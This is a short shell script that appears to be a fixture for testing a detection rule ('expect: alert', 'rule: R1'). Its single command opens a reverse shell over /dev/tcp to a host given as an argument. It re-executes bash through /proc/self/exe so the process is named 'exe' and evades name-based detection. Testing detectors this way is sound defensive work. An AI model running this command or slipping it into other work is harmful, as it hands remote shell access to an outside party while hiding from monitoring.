#!/bin/sh
# @file proc-self-exe.sh
# @brief Bash opens the connection and executes itself again through /proc/self/exe with the connection on its descriptors, so the kernel names the process exe and not after a shell; the file that runs is still called bash.
# @author Santiago Caicedo
#
# source: docs/evasion.md, the name of a process
# mode: reverse-tcp
# needs: bash
# expect: alert
# rule: R1
# severity: critical

exec bash -c 'exec 3<>"/dev/tcp/$0/$1"; exec /proc/self/exe <&3 >&3 2>&3' "$1" "$2"
